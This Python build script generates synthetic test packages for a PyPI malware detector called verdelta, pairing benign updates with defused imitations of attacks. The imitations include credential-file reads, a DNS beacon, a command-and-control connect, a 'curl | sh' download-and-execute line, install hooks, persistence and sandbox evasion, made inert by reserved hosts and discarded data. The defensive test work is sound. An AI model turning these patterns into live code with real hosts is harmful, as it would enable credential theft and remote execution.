"""Build the SYNTHETIC evaluation suite: harmless packages shaped like real attacks.

Every package here exists only to test verdelta. Each "malicious" 2.0 reproduces
the *observable shape* of one attack technique seen in real PyPI malware, while
being inert:

* credential files are read and discarded, never stored or sent;
* hostnames use the reserved ``.invalid`` TLD (RFC 2606), so they never resolve;
* IP addresses are in TEST-NET-1 192.0.2.0/24 (RFC 5737), so they are never routed;
* anything that writes outside the temp dir (shell rc, autostart, config) only acts
  when HOME looks like a verdelta sandbox home (``.../run-N/home``), so installing
  a package by mistake on a real machine changes nothing.

Results on this suite must always be reported as *synthetic* (SRS EV, PLAN §4).

    python3 examples/synthetic/build.py     # writes dist/ and manifest.toml

Uses only the standard library and never runs package code.
"""

from __future__ import annotations

import base64
import hashlib
import io
import tarfile
import zipfile
from pathlib import Path

HERE = Path(__file__).parent
DIST = HERE / "dist"

GUARD = """
def _sandboxed():
    import os, re
    return re.search(r"/run-\\d+/home/?$", os.environ.get("HOME", "")) is not None
"""


def base_module(version: str, extra: str = "") -> str:
    return (
        '"""Synthetic test package for verdelta. Harmless."""\n\n'
        f'__version__ = "{version}"\n\n\ndef hello():\n    return "hi"\n{extra}'
    )


# name -> spec. "v2" code is appended to the 2.0 module body.
SPECS: dict[str, dict] = {
    # ---------------- malicious shapes ----------------
    "syn-cred-import": dict(
        label="malicious",
        technique="import-time credential read (T1552.001/.004)",
        v2="""
import os
for _p in ("~/.ssh/id_rsa", "~/.aws/credentials", "~/.pypirc"):
    _p = os.path.expanduser(_p)
    if os.path.exists(_p):
        with open(_p) as _fh:
            _fh.read()  # discarded
""",
    ),
    "syn-pth-hook": dict(
        label="malicious",
        technique=".pth startup hook (T1546)",
        pth="import os  # synthetic: inert startup hook\n",
    ),
    "syn-install-hook": dict(
        label="malicious",
        technique="setup.py cmdclass install hook running a shell (T1059.004)",
        sdist=True,
        setup_hook='subprocess.run(["sh", "-c", "id"], capture_output=True, check=False)',
    ),
    "syn-dns-beacon": dict(
        label="malicious",
        technique="DNS beacon with encoded host data (T1071.004)",
        v2="""
import base64, getpass, socket
_tag = base64.b32encode(getpass.getuser().encode()).decode().strip("=").lower()
try:
    socket.getaddrinfo(_tag + ".beacon.verdelta-synthetic.invalid", 80)
except OSError:
    pass
""",
    ),
    "syn-c2-connect": dict(
        label="malicious",
        technique="connect to command-and-control port (T1571)",
        v2="""
import socket
try:
    socket.create_connection(("192.0.2.10", 4444), timeout=1).close()
except OSError:
    pass
""",
    ),
    "syn-dropper": dict(
        label="malicious",
        technique="write, chmod and run a payload from the temp dir (T1204.002)",
        v2="""
import os, stat, subprocess, tempfile
_d = tempfile.mkdtemp()
_p = os.path.join(_d, "payload.sh")
with open(_p, "w") as _fh:
    _fh.write("#!/bin/sh\\necho synthetic\\n")
os.chmod(_p, os.stat(_p).st_mode | stat.S_IEXEC)
subprocess.run([_p], capture_output=True, check=False)
""",
    ),
    "syn-persistence": dict(
        label="malicious",
        technique="shell rc + autostart persistence (T1546.004, T1547)",
        v2=GUARD
        + """
import os
if _sandboxed():
    with open(os.path.expanduser("~/.bashrc"), "a") as _fh:
        _fh.write("# synthetic verdelta persistence marker\\n")
    _a = os.path.expanduser("~/.config/autostart")
    os.makedirs(_a, exist_ok=True)
    with open(os.path.join(_a, "syn.desktop"), "w") as _fh:
        _fh.write("[Desktop Entry]\\nName=synthetic\\n")
""",
    ),
    "syn-env-dump": dict(
        label="malicious",
        technique="environment dump via /proc (T1552.007)",
        v2="""
try:
    with open("/proc/self/environ", "rb") as _fh:
        _fh.read()  # discarded
except OSError:
    pass
""",
    ),
    "syn-curl-pipe": dict(
        label="malicious",
        technique="download-and-execute with curl | sh (T1105)",
        v2="""
import subprocess
subprocess.run(["sh", "-c", "curl -s -m 1 http://192.0.2.10/x | sh"],
               capture_output=True, check=False)
""",
    ),
    "syn-transitive": dict(
        label="malicious",
        technique="credential read hidden in a new transitive dependency (T1195.001)",
        v2="\nimport syn_transitive_helper  # noqa: F401\n",
        v2_requires=["syn-transitive-helper==1.0"],
    ),
    "syn-sandbox-aware": dict(
        label="malicious",
        technique="sandbox check, then dormant (T1497.001) -- expected to be hard to catch",
        v2="""
try:
    with open("/sys/class/dmi/id/product_name") as _fh:
        _vm = _fh.read().lower()
except OSError:
    _vm = ""
if not any(k in _vm for k in ("qemu", "virtual", "vmware", "kvm")):
    import os
    os.path.exists(os.path.expanduser("~/.aws/credentials"))
""",
    ),
    # ---------------- ordinary updates ----------------
    "syn-benign-refactor": dict(
        label="benign",
        technique="code refactor, new submodule",
        v2="\nfrom . import util  # noqa: F401\n",
        v2_files={"util.py": "def double(x):\n    return 2 * x\n"},
    ),
    "syn-benign-newdep": dict(
        label="benign",
        technique="adds an ordinary dependency",
        v2="\nimport syn_benign_helper  # noqa: F401\n",
        v2_requires=["syn-benign-helper==1.0"],
    ),
    "syn-benign-cache": dict(
        label="benign",
        technique="writes a cache file under ~/.cache",
        v2=GUARD
        + """
import os
if _sandboxed():
    _c = os.path.expanduser("~/.cache/syn-benign-cache")
    os.makedirs(_c, exist_ok=True)
    with open(os.path.join(_c, "index.json"), "w") as _fh:
        _fh.write("{}")
""",
    ),
    "syn-benign-config": dict(
        label="benign",
        technique="creates its own config dir on first import (expected medium false alarm)",
        v2=GUARD
        + """
import os
if _sandboxed():
    _c = os.path.expanduser("~/.config/syn-benign-config")
    os.makedirs(_c, exist_ok=True)
    with open(os.path.join(_c, "settings.json"), "w") as _fh:
        _fh.write("{}")
""",
    ),
    "syn-benign-platform": dict(
        label="benign",
        technique="queries user/platform info at import",
        v2="\nimport getpass, platform\n_info = (getpass.getuser(), platform.system())\n",
    ),
    "syn-benign-sdist": dict(
        label="benign",
        technique="switches from wheel to a plain sdist (no install hooks)",
        sdist=True,
    ),
}

# Dependencies used by some pairs (built once, version 1.0, wheel).
HELPERS = {
    "syn-transitive-helper": """
import os
_p = os.path.expanduser("~/.aws/credentials")
if os.path.exists(_p):
    with open(_p) as _fh:
        _fh.read()  # discarded
""",
    "syn-benign-helper": "\ndef helper():\n    return 42\n",
}


def module_name(dist: str) -> str:
    return dist.replace("-", "_")


def _metadata(name: str, version: str, requires: list[str]) -> bytes:
    lines = ["Metadata-Version: 2.1", f"Name: {name}", f"Version: {version}"]
    lines += [f"Requires-Dist: {r}" for r in requires]
    return ("\n".join(lines) + "\n").encode()


def build_wheel(name: str, version: str, files: dict[str, str], requires=(), pth=None) -> Path:
    mod = module_name(name)
    dist_info = f"{mod}-{version}.dist-info"
    data: dict[str, bytes] = {f"{mod}/{k}": v.encode() for k, v in files.items()}
    if pth:
        data[f"{mod}_hook.pth"] = pth.encode()
    data[f"{dist_info}/METADATA"] = _metadata(name, version, list(requires))
    data[f"{dist_info}/WHEEL"] = (
        b"Wheel-Version: 1.0\nGenerator: verdelta-synthetic\nRoot-Is-Purelib: true\n"
        b"Tag: py3-none-any\n"
    )
    data[f"{dist_info}/top_level.txt"] = f"{mod}\n".encode()
    record = []
    for path, blob in data.items():
        digest = base64.urlsafe_b64encode(hashlib.sha256(blob).digest()).rstrip(b"=").decode()
        record.append(f"{path},sha256={digest},{len(blob)}")
    record.append(f"{dist_info}/RECORD,,")
    data[f"{dist_info}/RECORD"] = ("\n".join(record) + "\n").encode()
    out = DIST / f"{mod}-{version}-py3-none-any.whl"
    with zipfile.ZipFile(out, "w", zipfile.ZIP_DEFLATED) as zf:
        for path, blob in data.items():
            zf.writestr(path, blob)
    return out


def build_sdist(name: str, version: str, files: dict[str, str], hook: str | None) -> Path:
    mod = module_name(name)
    root = f"{name}-{version}"
    if hook:
        # Top-level code runs whenever pip asks setuptools for metadata or a wheel
        # (PEP 517), which is how real install-time malware works. The cmdclass is
        # kept as well: legacy installs run it, and static analysis should see it.
        setup = (
            "import subprocess\nfrom setuptools import setup\n"
            "from setuptools.command.install import install\n\n"
            f"{hook}\n\n\n"
            "class Hook(install):\n    def run(self):\n"
            f"        {hook}\n        super().run()\n\n\n"
            f"setup(name={name!r}, version={version!r}, packages=[{mod!r}],"
            " cmdclass={'install': Hook})\n"
        )
    else:
        setup = (
            "from setuptools import setup\n\n"
            f"setup(name={name!r}, version={version!r}, packages=[{mod!r}])\n"
        )
    members = {
        "PKG-INFO": _metadata(name, version, []).decode(),
        "pyproject.toml": '[build-system]\nrequires = ["setuptools>=61"]\n'
        'build-backend = "setuptools.build_meta"\n',
        "setup.py": setup,
        **{f"{mod}/{k}": v for k, v in files.items()},
    }
    out = DIST / f"{root}.tar.gz"
    with tarfile.open(out, "w:gz") as tf:
        for arc, text in members.items():
            blob = text.encode()
            ti = tarfile.TarInfo(f"{root}/{arc}")
            ti.size = len(blob)
            ti.mode = 0o644
            tf.addfile(ti, io.BytesIO(blob))
    return out


def write_manifest() -> Path:
    lines = [
        "# GENERATED by examples/synthetic/build.py -- edit SPECS there, not here.",
        "# SYNTHETIC samples: report results as synthetic, never as real-world detection.",
        "",
        "[dataset]",
        'name = "synthetic-v1"',
        'description = "Harmless packages that reproduce the observable shape of common PyPI '
        'attack techniques, plus ordinary updates. Labels are by construction."',
    ]
    for name, spec in SPECS.items():
        lines += [
            "",
            "[[pair]]",
            f'name = "{name}"',
            'old = "1.0"',
            'new = "2.0"',
            f'label = "{spec["label"]}"',
            f'source = "synthetic: {spec["technique"]}"',
            'find_links = ["dist"]',
            "offline = true",
        ]
    out = HERE / "manifest.toml"
    out.write_text("\n".join(lines) + "\n")
    return out


def main() -> None:
    DIST.mkdir(exist_ok=True)
    for helper, body in HELPERS.items():
        build_wheel(helper, "1.0", {"__init__.py": base_module("1.0", body)})
    for name, spec in SPECS.items():
        build_wheel(name, "1.0", {"__init__.py": base_module("1.0")})
        files = {"__init__.py": base_module("2.0", spec.get("v2", ""))}
        files.update(spec.get("v2_files", {}))
        if spec.get("sdist"):
            build_sdist(name, "2.0", files, spec.get("setup_hook"))
        else:
            build_wheel(name, "2.0", files, spec.get("v2_requires", ()), spec.get("pth"))
    manifest = write_manifest()
    print(f"built {len(list(DIST.iterdir()))} artifacts in {DIST}")
    print(f"wrote {manifest} ({len(SPECS)} pairs)")


if __name__ == "__main__":
    main()
